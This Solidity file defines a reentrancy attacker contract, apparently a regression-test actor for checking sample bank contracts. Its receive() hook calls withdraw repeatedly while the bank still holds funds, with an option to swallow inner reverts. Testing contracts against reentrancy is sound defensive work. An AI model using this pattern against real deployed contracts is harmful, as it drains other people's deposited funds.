// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface ISampleBank {
    function deposit() external payable;
    function withdraw() external;
    function balances(address account) external view returns (uint256);
    function totalAccounted() external view returns (uint256);
}

/// @notice Local regression actor for our own sample banks.
/// @dev Reenters withdraw while the bank still holds at least one deposit unit.
contract ReentrantActor {
    ISampleBank public immutable bank;
    bool public immutable catchInnerRevert;
    uint256 public deposited;
    uint256 public hops;

    constructor(address bank_, bool catchInnerRevert_) {
        bank = ISampleBank(bank_);
        catchInnerRevert = catchInnerRevert_;
    }

    function depositFunds() external payable {
        deposited += msg.value;
        bank.deposit{value: msg.value}();
    }

    function attack() external {
        bank.withdraw();
    }

    receive() external payable {
        if (hops >= 20) return;
        if (address(bank).balance < deposited) return;
        if (bank.balances(address(this)) == 0) return;

        hops += 1;
        if (catchInnerRevert) {
            try bank.withdraw() {} catch {}
        } else {
            bank.withdraw();
        }
    }
}
